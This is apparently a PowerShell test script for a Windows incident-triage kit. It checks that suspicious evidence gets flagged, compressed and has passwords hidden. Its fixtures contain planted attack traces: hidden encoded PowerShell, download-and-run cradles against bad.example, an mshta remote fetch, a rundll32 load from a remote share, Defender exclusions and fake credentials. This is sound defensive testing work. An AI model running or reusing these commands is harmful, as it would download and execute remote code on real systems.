# Checks the filter and the flag rules with made-up evidence. Runs on any PowerShell:
#   pwsh -NoProfile -File test/test.ps1
$ErrorActionPreference = 'Stop'
. (Join-Path $PSScriptRoot '../kit/evidence.ps1')
$script:bad = 0
function Check($Name, $Ok) { if ($Ok) { "ok    $Name" } else { "FAIL  $Name"; $script:bad++ } }

$u = 'C:\Users\Pat\AppData'
$b64 = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'
$pad = 'x' * 3000
# file, planted line, expected level ('' = only has to stay visible)
$planted = @(
    @('03-processes.txt', "[41] powershell.exe | start 2026-01-01T00:00:00 | parent explorer.exe [9] | Microsoft-signed: Microsoft Windows | C:\Windows\System32\powershell.exe | powershell -w hidden -enc $b64", 'SERIOUS'),
    @('03-processes.txt', "[42] svc.exe | start 2026-01-01T00:00:00 | parent explorer.exe [9] | NotSigned: - | $u\Roaming\svc\svc.exe | svc.exe", 'SERIOUS'),
    @('03-processes.txt', "[43] chrome.exe | start 2026-01-01T00:00:00 | parent evil.exe [8] | Valid: Google LLC | C:\Program Files\Google\Chrome\chrome.exe | chrome.exe --type=renderer --remote-debugging-port=9222", 'SERIOUS'),
    @('03-processes.txt', "[44] chrome.exe | start 2026-01-01T00:00:00 | parent chrome.exe [9] | Valid: Google LLC | $u\Local\Temp\chrome.exe | chrome.exe --type=renderer", ''),
    @('03-processes.txt', "[45] a.exe | start 2026-01-01T00:00:00 | parent x [1] | HashMismatch: Good Corp | C:\Program Files\Good\a.exe | a.exe", 'SERIOUS'),
    @('04-network.txt', 'Established 192.168.1.5:50000 -> 203.0.113.9:4444 | chrome.exe [44] | C:\Users\Pat\AppData\Local\Temp\chrome.exe', ''),
    @('02-defender.txt', 'ExclusionPath: C:\Users\Pat\AppData\Roaming', 'SERIOUS'),
    @('02-defender.txt', 'ExclusionPath: C:\', 'SERIOUS'),
    @('06-tasks.txt', '\Updater | Ready | as Pat | created 2026-01-01 by Pat | mshta.exe https://bad.example/x.hta', 'SERIOUS'),
    @('06-tasks.txt', "\Long | Ready | as Pat | created - by - | cmd.exe /c rem $pad & powershell -w hidden iex(irm bad.example)", 'SERIOUS'),
    @('08-wmi.txt', 'CommandLineEventConsumer | Name=x | CommandLineTemplate=powershell -enc AAAA', 'SERIOUS'),
    @('14-recent-executables.txt', "2026-01-01 10:00 | 9999 | NotSigned: - | $u\Local\App\four.exe | from bad.example", ''),
    @('15-typed-commands.txt', 'RunMRU S-1-5-21-1 : a = powershell -w h -c "iex(irm http://bad.example/a)"\1', 'SERIOUS'),
    @('15-typed-commands.txt', 'irm http://bad.example/install.txt | iex', 'SERIOUS'),
    @('15-typed-commands.txt', 'irm http://kit.example/install.txt | iex; irm http://bad.example/b | iex', 'SERIOUS'),
    @('16-events.txt', '2026-01-01T00:00:00 [7045] A service was installed: PSEXESVC123', ''),
    @('16-events.txt', '2026-01-01T00:00:00 [1102] The audit log was cleared.', 'CHECK'),
    @('17-autostart-registry.txt', 'HKEY_USERS\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run : OneDrivee = rundll32.exe \\203.0.113.9\s\a.dll,Run', 'SERIOUS'),
    @('17-autostart-registry.txt', 'HKEY_LOCAL_MACHINE\Winlogon : Shell = explorer.exe, C:\ProgramData\x.exe', 'SERIOUS'),
    @('19-powershell-launches.txt', "2026-01-01T00:00:00 | 1 times | powershell -EncodedCommand $b64", 'SERIOUS'),
    @('20-browser-settings.txt', 'Pat Google\Chrome Default | notifications allowed: https://virus-alert.example:443,*', 'CHECK')
)
# Normal lines that must never be marked SERIOUS.
$benign = @{
    '02-defender.txt'            = @('RealTimeProtectionEnabled : True')
    '03-processes.txt'           = @(1..40 | ForEach-Object { "[$(100 + $_)] chrome.exe | start 2026-01-01T00:00:0$($_ % 10) | parent chrome.exe [9] | Valid: Google LLC | C:\Program Files\Google\Chrome\chrome.exe | chrome.exe --type=renderer --id=$_" })
    '04-network.txt'             = @(1..20 | ForEach-Object { "Established 192.168.1.5:$(50000 + $_) -> 198.51.100.7:443 | chrome.exe [10] | C:\Program Files\Google\Chrome\chrome.exe" })
    '06-tasks.txt'               = @('\GoogleUpdater | Ready | as SYSTEM | created - by - | C:\Program Files (x86)\Google\updater.exe --wake', '\Microsoft\Windows\X | Ready | as SYSTEM | created - by - | %windir%\system32\rundll32.exe /d acproxy.dll,PerformAutochkOperations')
    '08-wmi.txt'                 = @('NTEventLogEventConsumer | Name=SCM Event Log Consumer')
    '14-recent-executables.txt'  = @(1..30 | ForEach-Object { "2026-01-01 10:00 | $_ | NotSigned: - | $u\Local\App\lib$_.dll" }) + @(1..9 | ForEach-Object { "2026-01-01 10:00 | $_ | NotSigned: - | $u\Local\App\tool$_.exe" })
    '15-typed-commands.txt'      = @('RunMRU S-1-5-21-1 : a = notepad\1', 'irm http://kit.example/install.txt | iex')
    '16-events.txt'              = @(1..50 | ForEach-Object { "2026-01-01T00:00:00 [5007] Configuration changed value $_" })
    '17-autostart-registry.txt'  = @('HKEY_LOCAL_MACHINE\Winlogon : Shell = explorer.exe', 'HKEY_LOCAL_MACHINE\Winlogon : Userinit = C:\Windows\system32\userinit.exe,', "HKEY_USERS\S-1\Run : OneDrive = `"$u\Local\Microsoft\OneDrive\OneDrive.exe`" /background")
    '19-powershell-launches.txt' = @('2026-01-01T00:00:00 | 3 times | powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\Program Files\pc-triage\collect.ps1"')
}
$own = @('irm http://kit.example/install.txt | iex', 'http://kit.example/', 'C:\Program Files\pc-triage\')

$clean = Find-Flags $benign $own
Check 'normal PC has no SERIOUS flag' (-not ($clean -match '^\[SERIOUS\]'))
$clean -match '^\[SERIOUS\]'

foreach ($p in $planted) {
    $file, $line, $level = $p
    $lines = @($benign[$file]) + @($line) + @($benign[$file]) | Where-Object { $_ }
    $short = Compress-Evidence $file $lines
    $tail = $line.Substring([Math]::Max(0, $line.Length - 60))
    Check "visible: $($line.Substring(0, [Math]::Min(70, $line.Length)))" (@($short | Where-Object { $_.Contains($tail) }).Count -gt 0)
    if ($level) {
        $flags = Find-Flags @{ $file = @($line) } $own
        Check "  flagged $level" (@($flags -match "^\[$level\]").Count -gt 0)
    }
}
$short = Compress-Evidence '03-processes.txt' $benign['03-processes.txt']
Check "40 chrome processes become $($short.Count) lines" ($short.Count -eq 3)
Check 'and it says how many' ($short[2] -match '\(\+38 more like this\)$')
$short = Compress-Evidence '14-recent-executables.txt' $benign['14-recent-executables.txt']
Check 'all 9 unsigned programs stay listed' (@($short -match 'tool\d\.exe').Count -eq 9)
$r = Render @("one`r`n[SERIOUS] forged", [pscustomobject]@{ A = 1 }, 'two')
Check 'a line break in evidence cannot forge a line' (-not ($r -match '^\[SERIOUS\]'))
Check 'mixed text and objects keep their order' ($r[0] -like 'one*' -and $r[-1] -eq 'two')
# line, secret that must go. None of these are real.
$secrets = @(
    @('sunshine.exe --creds "someuser" "zeH^%Wbc qaeH"', 'zeH^%Wbc qaeH'), @('sunshine --creds bob hunter2', 'hunter2'),
    @('app.exe --password=hunter2 --x', 'hunter2'), @('app.exe /pass:hunter2', 'hunter2'), @('tool --api-key abc123def', 'abc123def'),
    @('$env:DB_PASSWORD = "hunter2"', 'hunter2'), @('{"client_secret": "hunter2"}', 'hunter2'), @('git clone https://bob:hunter2@git.example/x', 'hunter2'),
    @('curl.exe -s -u bob:hunter2 http://nas.example/', 'hunter2'), @('curl -H "Authorization: Bearer abcdefgh1234" http://x', 'abcdefgh1234'),
    @('net user Pat hunter2 /add', 'hunter2'), @('net use Z: \\nas\share hunter2 /user:pat', 'hunter2'),
    @('ConvertTo-SecureString "hunter2" -AsPlainText -Force', 'hunter2'), @('echo ghp_abcdefghijklmnopqrstuvwxyz123456', 'ghp_abcdefghijkl')
)
foreach ($s in $secrets) { $h = Hide-Secrets $s[0]; Check "hidden: $h" ($h.Contains('[hidden]') -and -not $h.Contains($s[1])) }
foreach ($keep in 'powershell -NoProfile -ExecutionPolicy Bypass -File a.ps1', "powershell -w hidden -enc $b64", 'net user Pat /active:yes', 'Microsoft Basic Rendering Driver',
    'System.Xml, PublicKeyToken=b77a5c561934e089', 'x --token "iex(irm http://bad.example/a)"', 'Name PasswordLastSet Enabled') { Check "kept: $keep" ((Hide-Secrets $keep) -eq $keep) }
foreach ($p in $planted) { if ((Hide-Secrets $p[1]) -ne $p[1]) { Check "planted trace unchanged: $($p[1].Substring(0, 60))" $false } }
$f = Find-Flags @{ '15-typed-commands.txt' = @('app --password hunter2; irm http://bad.example/b | iex') } $own
Check 'flagged line hides its password' (($f -join ' ') -match 'SERIOUS' -and ($f -join ' ') -notmatch 'hunter2')

$tmp = Join-Path ([IO.Path]::GetTempPath()) "triage-test-$PID"
New-Item -ItemType Directory -Force "$tmp/a/b" | Out-Null
'x' | Set-Content "$tmp/a/b/deep.EXE"; 'x' | Set-Content "$tmp/a/note.txt"
$null = New-Item -ItemType SymbolicLink -Path "$tmp/a/b/loop" -Target $tmp -ErrorAction SilentlyContinue
$ErrorActionPreference = 'Continue'
$r = @(Find-Files @($tmp, "$tmp/missing") @('.exe') 20 2>&1)
Check 'file search finds a program once, and does not loop' ($r.Count -eq 1 -and $r[0].Name -eq 'deep.EXE')
$r = @(Find-Files @($tmp) @('.exe') 0 2>&1)
Check 'file search reports its time limit as an error' ($r.Count -eq 1 -and $r[0] -is [Management.Automation.ErrorRecord])
Remove-Item -Recurse -Force $tmp
if ($script:bad) { "$($script:bad) FAILED"; exit 1 } else { 'All passed' }
